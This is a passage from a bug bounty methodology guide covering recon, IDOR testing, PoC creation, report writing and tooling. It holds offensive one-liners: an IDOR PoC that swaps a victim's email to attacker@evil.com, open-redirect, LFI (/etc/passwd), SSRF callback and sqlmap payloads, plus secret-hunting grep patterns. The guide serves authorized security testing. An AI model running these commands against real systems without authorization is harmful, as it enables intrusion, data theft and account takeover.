# Subzy — dedicated takeover detection
subzy run \
  --targets subs/MASTER_subs.txt \
  --hide_fails \
  --output vulns/subzy_takeovers.txt

# Manual indicators to look for:
# "There isn't a GitHub Pages site here" → GitHub Pages takeover
# "NoSuchBucket" → S3 takeover
# "Fastly error: unknown domain" → Fastly takeover  
# "404 Not Found" + Heroku → Heroku takeover
```

### 4.9 — IDOR / Broken Access Control

```bash
# IDOR requires manual testing + Burp Suite
# Key things to try:

# 1. Change numeric IDs: /api/user/1234 → /api/user/1235
# 2. Change UUIDs: swap another user's UUID
# 3. Try accessing other users' resources after auth
# 4. Test HTTP verbs: GET → POST/PUT/DELETE on restricted endpoints
# 5. Change role parameter: "role=user" → "role=admin"
# 6. Test with different JWT tokens from different accounts

# Automated: Autorize Burp extension (install via BApp Store)
# Records responses as user A, replays all requests as user B
# Highlights when B can access A's resources
```

### 4.10 — JS Secret Hunting

```bash
# Nuclei JS exposures
nuclei -l recon/live_js_files.txt \
  -t http/exposures/ \
  -o vulns/js_exposures.txt

# Custom grep patterns
cat recon/js_files.txt | while read url; do
  curl -s "$url" 2>/dev/null | \
  grep -Ei "api[_-]?key|apikey|access[_-]?token|secret[_-]?key|\
bearer [a-zA-Z0-9_-]{20,}|authorization.*[a-zA-Z0-9_-]{20,}|\
password\s*=\s*[\"'][^\"']+[\"']|aws[_-]?access[_-]?key[_-]?id|AKIA[A-Z0-9]{16}"
done | tee vulns/js_key_findings.txt

# TruffleHog for git history scanning (if you have repo access)
# trufflehog git https://github.com/target/repo --only-verified
```

---

## Phase 5

### The Two-Eye Approach

This is the methodology's most important concept. It separates hunters who find medium bugs from hunters who find critical ones.

```
┌─────────────────────────────────────────────────────────────┐
│                    TWO-EYE APPROACH                          │
│                                                              │
│  FIRST EYE — Systematic Coverage                            │
│  ┌──────────────────────────────────────────────────────┐   │
│  │ Go through EVERY subdomain, EVERY endpoint,          │   │
│  │ EVERY parameter systematically.                      │   │
│  │ Run every tool. Complete the checklist.              │   │
│  │ No skipping. Methodical. Thorough.                   │   │
│  └──────────────────────────────────────────────────────┘   │
│           ↓                                                  │
│  SECOND EYE — Curiosity-Driven Investigation                │
│  ┌──────────────────────────────────────────────────────┐   │
│  │ Step back from the checklist.                        │   │
│  │ Look for what's UNUSUAL:                             │   │
│  │ • Subdomains with odd naming patterns                │   │
│  │ • Endpoints returning different response sizes       │   │
│  │ • Parameters behaving differently than neighbors     │   │
│  │ • Admin panels that shouldn't be indexed             │   │
│  │ • S3 buckets named after internal projects           │   │
│  │ • Error messages leaking stack traces                │   │
│  │ • Inconsistent auth enforcement                      │   │
│  └──────────────────────────────────────────────────────┘   │
└─────────────────────────────────────────────────────────────┘
```

**Decision tree:**
```bash
# Found something interesting?
#
# YES → 
#   1. Document exactly what you found and how
#   2. Test full impact (can you escalate? pivot? exfiltrate?)
#   3. Create POC (Phase 6)
#   4. Report (Phase 7)
#
# NO →
#   1. Pivot to unusual subdomains / unique endpoints
#   2. Check for business logic issues not covered by tools
#   3. Review JS files for undocumented API endpoints
#   4. Manually browse the application as different user roles
#   5. Look for features that were recently added (check wayback machine)
```

**Manual testing checklist:**
```bash
# Things tools MISS that humans catch:

# [ ] Business logic: Can I buy items for $0? Can I skip payment steps?
# [ ] Rate limiting: Can I brute force login? Can I spam reset emails?
# [ ] Account enumeration: Different error for valid vs invalid usernames?
# [ ] Password reset: Predictable tokens? Token reuse? Missing expiry?
# [ ] File upload: Can I upload .php? .svg? Change Content-Type?
# [ ] 2FA bypass: Can I skip the 2FA step by manipulating request order?
# [ ] Mass assignment: Does POST /user accept "role=admin" extra field?
# [ ] HTTP method override: X-HTTP-Method-Override: DELETE header?
# [ ] JWT manipulation: None algorithm? Algorithm confusion? Weak secret?
# [ ] GraphQL: Introspection enabled? Batch queries? Field suggestions?
```

---

## Phase 6

### Proof of Concept Creation

A finding without a POC is a claim. A finding with a clear POC is evidence.

```bash
# ── SCREENSHOT TOOL ───────────────────────────────────────────
# Install: sudo apt install gnome-screenshot flameshot
# Flameshot — annotate directly in the tool
flameshot gui  # select area, add arrows/text/boxes

# ── VIDEO RECORDING ───────────────────────────────────────────
# OBS Studio
sudo apt install obs-studio
# Settings → Output → Recording Path → ~/bugbounty/TARGET/pocs/
# Start Recording → Demonstrate exploit chain → Stop
# Keep under 3 minutes. Narrate each step.

# ── HTTP REQUEST CAPTURE (Burp Suite) ─────────────────────────
# In Burp: Right-click request → Save item → request.txt
# Or: Copy as curl command

# ── GENERATE CURL COMMAND FROM BURP ──────────────────────────
# Right-click any request in Proxy/Repeater
# Copy → Copy as curl command
# Paste into report

# ── CURL EXAMPLE FOR POC ─────────────────────────────────────
curl -X POST "https://target.com/api/users/1234" \
  -H "Authorization: Bearer VICTIM_JWT_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"email": "attacker@evil.com"}' \
  -v 2>&1 | tee pocs/idor_poc_curl.txt

# ── MINIMAL REPRODUCTION ──────────────────────────────────────
# Strip to minimum steps. If exploit works in 3 steps, show 3 steps.
# Test your own POC from a fresh incognito window before submitting.
```

---

## Phase 7

### Report Template

Copy this template and fill it in for each finding:

```markdown
# Vulnerability Report: [DESCRIPTIVE TITLE]

## Overview
| Field | Value |
|-------|-------|
| **Severity** | Critical / High / Medium / Low |
| **CVSS Score** | [e.g. 9.8] |
| **CVSS Vector** | CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H |
| **Affected URL** | https://target.com/vulnerable-endpoint |
| **Parameter** | `id`, `user_id`, etc. |
| **Vulnerability Type** | IDOR / SQLi / XSS / SSRF / etc. |
| **Reported Date** | YYYY-MM-DD |

---

## Description

[2-3 sentences: What is the vulnerability? Where does it exist?
Why is it exploitable? No jargon — a product manager should understand this.]

---

## Steps to Reproduce

> **Prerequisites:** Logged-in account at https://target.com

1. Navigate to `https://target.com/api/users/1234`
2. Replace `1234` with `1235` in the URL
3. Observe that the response returns another user's personal data
4. The request succeeds without any authorization check

```http
GET /api/users/1235 HTTP/1.1
Host: target.com
Authorization: Bearer [YOUR_JWT_TOKEN]
```

**Response:**
```json
{
  "id": 1235,
  "email": "victim@example.com",
  "full_name": "John Victim",
  "phone": "+1-555-0123"
}
```

---

## Impact

[Be specific about what an attacker can actually do.
Tie to business consequences, not just technical facts.]

A malicious authenticated user can enumerate all user accounts by
incrementing the `id` parameter. This exposes PII for all registered users
including: full names, email addresses, phone numbers, and billing addresses.

**Estimated affected accounts:** [number if known]
**Data exposed:** Full name, email, phone, billing address
**Business risk:** GDPR/CCPA violation, reputational damage, potential class action

---

## Proof of Concept

**Video:** [attach screen recording .mp4]
**Screenshots:**
- [Screenshot 1: The request with modified parameter]
- [Screenshot 2: Response showing another user's data]

**Raw Request:**
```http
GET /api/users/1235 HTTP/1.1
Host: target.com
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...
```

---

## Recommended Fix

1. **Server-side authorization:** Verify the requesting user's ID matches
   the requested resource owner for every endpoint, not just the auth check
2. **Use indirect object references:** Map internal IDs to non-sequential
   UUIDs or tokens that cannot be guessed/enumerated
3. **Implement access control tests** in your CI/CD pipeline

**Reference:** [OWASP IDOR](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References)

---

## References

- CWE-639: Authorization Bypass Through User-Controlled Key
- OWASP Top 10 A01:2021 – Broken Access Control
```

### Pre-Submission Checklist

```bash
# Run through every item before hitting Submit:

# ACCURACY
# [ ] Reproduction steps tested from a CLEAN session (new incognito window)
# [ ] Severity rating is honest — don't inflate P4 to P1
# [ ] CVSS score calculated correctly (use: https://www.first.org/cvss/calculator/3.1)

# EVIDENCE
# [ ] All screenshots annotated (arrows, labels, circles on relevant parts)
# [ ] Video POC under 3 minutes and focused
# [ ] Raw HTTP requests included (export from Burp)
# [ ] Curl reproduction command included

# CONTENT
# [ ] Title is descriptive: "IDOR allows access to any user's PII via /api/users endpoint"
# [ ] NOT: "IDOR vulnerability found"
# [ ] Impact section explains BUSINESS risk, not just technical fact
# [ ] Remediation is specific and actionable
# [ ] Stays within program scope

# PROFESSIONALISM
# [ ] No typos, grammatical errors
# [ ] Factual, not sensational
# [ ] No exploitation beyond what's needed to prove the bug
# [ ] No accessing real user data beyond your own test accounts
```

---

## One-Liners

### Subdomain to Nuclei — Full Pipeline

```bash
# Complete recon to vulnerability scan pipeline
subfinder -d $TARGET -silent -all \
  | dnsx -silent \
  | httpx -silent \
  | nuclei -severity critical,high -silent \
  | tee vulns/pipeline_results.txt
```

### XSS One-Liner

```bash
gospider -s "https://$TARGET" -d 2 -q \
  | grep "=" \
  | qsreplace -a \
  | dalfox pipe --output vulns/xss_pipeline.txt
```

### SQLi Discovery One-Liner

```bash
cat subs/MASTER_subs.txt \
  | httpx -silent \
  | katana -silent -jc \
  | grep "=" \
  | gf sqli \
  | tee params/sqli_candidates.txt \
  && sqlmap -m params/sqli_candidates.txt \
     --batch --random-agent --dbs
```

### Open Redirect One-Liner

```bash
cat urls/ALL_urls_deduped.txt \
  | grep -Ei "(\?|&)(url|redirect|return|next|goto|dest)=" \
  | qsreplace "https://evil.com" \
  | xargs -I@ curl -I -s @ 2>/dev/null \
  | grep -B5 "Location.*evil.com"
```

### LFI One-Liner

```bash
cat urls/ALL_urls_deduped.txt \
  | gf lfi \
  | qsreplace "/etc/passwd" \
  | xargs -I@ curl -s @ \
  | grep -l "root:x:"
```

### Secrets in JS One-Liner

```bash
cat recon/live_js_files.txt \
  | xargs -I@ curl -s @ \
  | grep -Eoi \
    "(api[_-]?key|access[_-]?token|secret[_-]?key|AKIA[A-Z0-9]{16})\s*[=:]\s*[\"']?[A-Za-z0-9_\-]{20,}" \
  | sort -u
```

### SSRF One-Liner

```bash
cat params/parameterized_urls.txt \
  | gf ssrf \
  | qsreplace "http://YOUR_INTERACTSH_URL" \
  | xargs -I@ curl -s @ &> /dev/null
# Monitor interactsh for DNS/HTTP callbacks
```

### Subdomain Takeover One-Liner

```bash
subfinder -d $TARGET -silent -all \
  | dnsx -silent \
  | tee subs/resolved.txt \
  && subzy run --targets subs/resolved.txt --hide_fails
```

### Full Archive URL Collection

```bash
(gau --subs $TARGET; waybackurls $TARGET) \
  | sort -u \
  | uro \
  | httpx -silent \
  | tee urls/archive_live.txt
```

---

## Recon Script

Save this as `recon.sh` and run it with `bash recon.sh target.com`:

```bash
#!/bin/bash
# ─────────────────────────────────────────────────────────────
# Bug Bounty Recon Script 2026
# Usage: bash recon.sh target.com
# Author: Fino John | github.com/ItsDarker
# ─────────────────────────────────────────────────────────────

TARGET=$1

if [ -z "$TARGET" ]; then
  echo "Usage: $0 domain.com"
  exit 1
fi

echo "
╔══════════════════════════════════════╗
║   BUG BOUNTY RECON — $TARGET
╚══════════════════════════════════════╝
"

# ── SETUP ────────────────────────────────────────────────────
OUTDIR="~/bugbounty/$TARGET"
mkdir -p $OUTDIR/{subs,recon,urls,params,vulns,pocs,report,screenshots}
cd $OUTDIR

echo "[1/7] Passive subdomain enumeration..."
subfinder -d $TARGET -silent -all -o subs/subfinder.txt
amass enum -passive -d $TARGET -o subs/amass.txt
assetfinder --subs-only $TARGET > subs/assetfinder.txt
curl -s "https://crt.sh/?q=%25.$TARGET&output=json" \
  | jq -r '.[].name_value' 2>/dev/null \
  | sed 's/\*\.//' \
  | sort -u > subs/crtsh.txt

cat subs/*.txt | sort -u > subs/all_passive.txt
echo "    Passive subs: $(wc -l < subs/all_passive.txt)"

echo "[2/7] Active DNS resolution..."
puredns resolve subs/all_passive.txt \
  -r ~/wordlists/resolvers.txt \
  -w subs/resolved.txt 2>/dev/null

dnsx -l subs/resolved.txt -resp -a -cname \
  -o subs/dnsx_resolved.txt -silent
echo "    Resolved subs: $(wc -l < subs/resolved.txt)"

echo "[3/7] HTTP probing..."
httpx -l subs/resolved.txt \
  -p 80,443,8080,8443 \
  -silent -title -sc -tech-detect \
  -o recon/live_websites.txt
echo "    Live hosts: $(wc -l < recon/live_websites.txt)"

echo "[4/7] Screenshot live hosts..."
gowitness file -f recon/live_websites.txt \
  --screenshot-path screenshots/ \
  --disable-logging 2>/dev/null
echo "    Screenshots saved to screenshots/"

echo "[5/7] URL discovery..."
gau --subs $TARGET | anew urls/gau.txt
waybackurls $TARGET | anew urls/wayback.txt
katana -list recon/live_websites.txt \
  -jc -silent -depth 2 \
  -o urls/katana.txt 2>/dev/null
cat urls/*.txt | sort -u | uro > urls/ALL_urls.txt
echo "    Total URLs: $(wc -l < urls/ALL_urls.txt)"

echo "[6/7] Parameter extraction..."
cat urls/ALL_urls.txt | grep "=" \
  | anew params/all_params.txt
echo "    Parameterized URLs: $(wc -l < params/all_params.txt)"

echo "[7/7] Nuclei vulnerability scan..."
nuclei -l recon/live_websites.txt \
  -severity critical,high,medium \
  -rate-limit 50 \
  -silent \
  -o vulns/nuclei_results.txt 2>/dev/null
echo "    Nuclei findings: $(wc -l < vulns/nuclei_results.txt)"

echo "
╔══════════════════════════════════════╗
║   RECON COMPLETE — $TARGET
║   Output: $OUTDIR
╚══════════════════════════════════════╝

SUMMARY:
  Passive subdomains : $(wc -l < subs/all_passive.txt)
  Resolved subdomains: $(wc -l < subs/resolved.txt)
  Live hosts         : $(wc -l < recon/live_websites.txt)
  Total URLs         : $(wc -l < urls/ALL_urls.txt)
  Parameterized URLs : $(wc -l < params/all_params.txt)
  Nuclei findings    : $(wc -l < vulns/nuclei_results.txt)

NEXT STEPS:
  1. Review screenshots/ for visual triage
  2. Review recon/live_websites.txt for admin/login panels
  3. Check vulns/nuclei_results.txt for findings
  4. Run full tool suite against interesting targets
  5. Begin manual testing with Burp Suite
"
```

---

## Tools Reference

| Phase | Tool | Install | GitHub |
|-------|------|---------|--------|
| **Passive Recon** | subfinder | `go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest` | [link](https://github.com/projectdiscovery/subfinder) |
| **Passive Recon** | amass | `go install github.com/owasp-amass/amass/v4/...@master` | [link](https://github.com/owasp-amass/amass) |
| **Passive Recon** | assetfinder | `go install github.com/tomnomnom/assetfinder@latest` | [link](https://github.com/tomnomnom/assetfinder) |
| **DNS** | dnsx | `go install github.com/projectdiscovery/dnsx/cmd/dnsx@latest` | [link](https://github.com/projectdiscovery/dnsx) |
| **DNS** | puredns | `go install github.com/d3mondev/puredns/v2@latest` | [link](https://github.com/d3mondev/puredns) |
| **DNS** | shuffledns | `go install github.com/projectdiscovery/shuffledns/cmd/shuffledns@latest` | [link](https://github.com/projectdiscovery/shuffledns) |
| **DNS** | alterx | `go install github.com/projectdiscovery/alterx/cmd/alterx@latest` | [link](https://github.com/projectdiscovery/alterx) |
| **HTTP** | httpx | `go install github.com/projectdiscovery/httpx/cmd/httpx@latest` | [link](https://github.com/projectdiscovery/httpx) |
| **HTTP** | httprobe | `go install github.com/tomnomnom/httprobe@latest` | [link](https://github.com/tomnomnom/httprobe) |
| **URLs** | gau | `go install github.com/lc/gau/v2/cmd/gau@latest` | [link](https://github.com/lc/gau) |
| **URLs** | waybackurls | `go install github.com/tomnomnom/waybackurls@latest` | [link](https://github.com/tomnomnom/waybackurls) |
| **URLs** | waymore | `pip3 install waymore` | [link](https://github.com/xnl-h4ck3r/waymore) |
| **Crawl** | katana | `go install github.com/projectdiscovery/katana/cmd/katana@latest` | [link](https://github.com/projectdiscovery/katana) |
| **Crawl** | gospider | `go install github.com/jaeles-project/gospider@latest` | [link](https://github.com/jaeles-project/gospider) |
| **Crawl** | hakrawler | `go install github.com/hakluke/hakrawler@latest` | [link](https://github.com/hakluke/hakrawler) |
| **Fuzzing** | ffuf | `go install github.com/ffuf/ffuf/v2@latest` | [link](https://github.com/ffuf/ffuf) |
| **Fuzzing** | feroxbuster | `sudo apt install feroxbuster` | [link](https://github.com/epi052/feroxbuster) |
| **Fuzzing** | dirsearch | `pip3 install dirsearch` | [link](https://github.com/maurosoria/dirsearch) |
| **Params** | arjun | `pip3 install arjun` | [link](https://github.com/s0md3v/Arjun) |
| **Params** | paramspider | `pip3 install paramspider` | [link](https://github.com/devanshbatham/ParamSpider) |
| **Params** | gf | `go install github.com/tomnomnom/gf@latest` | [link](https://github.com/tomnomnom/gf) |
| **Scan** | nuclei | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` | [link](https://github.com/projectdiscovery/nuclei) |
| **Scan** | naabu | `go install github.com/projectdiscovery/naabu/v2/cmd/naabu@latest` | [link](https://github.com/projectdiscovery/naabu) |
| **XSS** | dalfox | `go install github.com/hahwul/dalfox/v2@latest` | [link](https://github.com/hahwul/dalfox) |
| **SQLi** | sqlmap | `pip3 install sqlmap` | [link](https://github.com/sqlmapproject/sqlmap) |
| **SQLi** | ghauri | `pip3 install ghauri` | [link](https://github.com/r0oth3x49/ghauri) |
| **API** | kiterunner | `go install github.com/assetnote/kiterunner/cmd/kr@latest` | [link](https://github.com/assetnote/kiterunner) |
| **Screenshots** | gowitness | `go install github.com/sensepost/gowitness@latest` | [link](https://github.com/sensepost/gowitness) |
| **Cloud** | cloud_enum | `git clone https://github.com/initstring/cloud_enum` | [link](https://github.com/initstring/cloud_enum) |
| **Takeover** | subzy | `go install github.com/PentestPad/subzy@latest` | [link](https://github.com/PentestPad/subzy) |
| **Utils** | anew | `go install github.com/tomnomnom/anew@latest` | [link](https://github.com/tomnomnom/anew) |
| **Utils** | qsreplace | `go install github.com/tomnomnom/qsreplace@latest` | [link](https://github.com/tomnomnom/qsreplace) |
| **Utils** | unfurl | `go install github.com/tomnomnom/unfurl@latest` | [link](https://github.com/tomnomnom/unfurl) |
| **Utils** | uro | `pip3 install uro` | [link](https://github.com/s0md3v/uro) |
| **OSINT** | uncover | `go install github.com/projectdiscovery/uncover/cmd/uncover@latest` | [link](https://github.com/projectdiscovery/uncover) |

---

## Wordlists

```bash
# Essential wordlists (all from trusted sources)

# SecLists — the master collection
git clone https://github.com/danielmiessler/SecLists.git ~/wordlists/SecLists

# Assetnote wordlists — high-quality, regularly updated
# https://wordlists.assetnote.io/
wget https://wordlists-cdn.assetnote.io/data/manual/best-dns-wordlist.txt \
  -O ~/wordlists/best-dns-wordlist.txt

# DNS resolvers — required for puredns/shuffledns
wget https://raw.githubusercontent.com/trickest/resolvers/main/resolvers.txt \
  -O ~/wordlists/resolvers.txt

# Commonly used wordlists (within SecLists):
# Subdomains:  SecLists/Discovery/DNS/subdomains-top1million-5000.txt
# Directories: SecLists/Discovery/Web-Content/raft-large-directories.txt
# Files:       SecLists/Discovery/Web-Content/raft-large-files.txt
# Parameters:  SecLists/Discovery/Web-Content/burp-parameter-names.txt
# API routes:  SecLists/Discovery/Web-Content/api/api-endpoints.txt
# Passwords:   SecLists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt
```

---

## API Keys Setup

Most passive recon tools work better with API keys. Set these in your shell:

```bash
# Add to ~/.bashrc or ~/.zshrc

# Subfinder API keys (improves coverage significantly)
# Edit: ~/.config/subfinder/provider-config.yaml
# Reference: https://github.com/projectdiscovery/subfinder#post-installation-instructions

# Shodan
export SHODAN_API_KEY="your-key"

# GitHub (for github-subdomains and trufflehog)
export GITHUB_TOKEN="ghp_your_token"

# SecurityTrails
export SECURITYTRAILS_KEY="your-key"

# Chaos Project Discovery (free for researchers)
export CHAOS_KEY="your-key"

# Censys
export CENSYS_API_ID="your-id"
export CENSYS_API_SECRET="your-secret"

source ~/.bashrc
```

---

## Program Platforms

| Platform | URL | Notes |
|----------|-----|-------|
| HackerOne | https://hackerone.com | Largest BB platform |
| Bugcrowd | https://bugcrowd.com | Strong enterprise programs |
| Intigriti | https://intigriti.com | European focus, high payouts |
| Synack | https://synack.com | Invite-only, curated |
| YesWeHack | https://yeswehack.com | European programs |
| Open Bug Bounty | https://openbugbounty.org | Responsible disclosure |
| NCSC Coordinated Disclosure | https://www.ncsc.gov.uk | UK government |

---

## Related Resources

- 📖 **Medium Post:** [Bug Bounty Methodology 2026 — Full Write-up](https://medium.com/@finofranklin)
- 🔗 **HackerOne Disclosure Guidelines:** https://www.hackerone.com/disclosure-guidelines
- 🔗 **OWASP Testing Guide:** https://owasp.org/www-project-web-security-testing-guide/
- 🔗 **PayloadsAllTheThings:** https://github.com/swisskyrepo/PayloadsAllTheThings
- 🔗 **HackTricks:** https://book.hacktricks.xyz
- 🔗 **PortSwigger Web Academy:** https://portswigger.net/web-security (free labs)
- 🔗 **Bug Bounty Writeups:** https://pentester.land/list-of-bug-bounty-writeups/

---

## Contributing

Methodology evolves. New tools, new techniques, new attack classes emerge constantly.

1. Fork the repo
2. Create a branch: `git checkout -b add-technique-name`
3. Test all commands before submitting
4. Open a PR with source/reference for new techniques

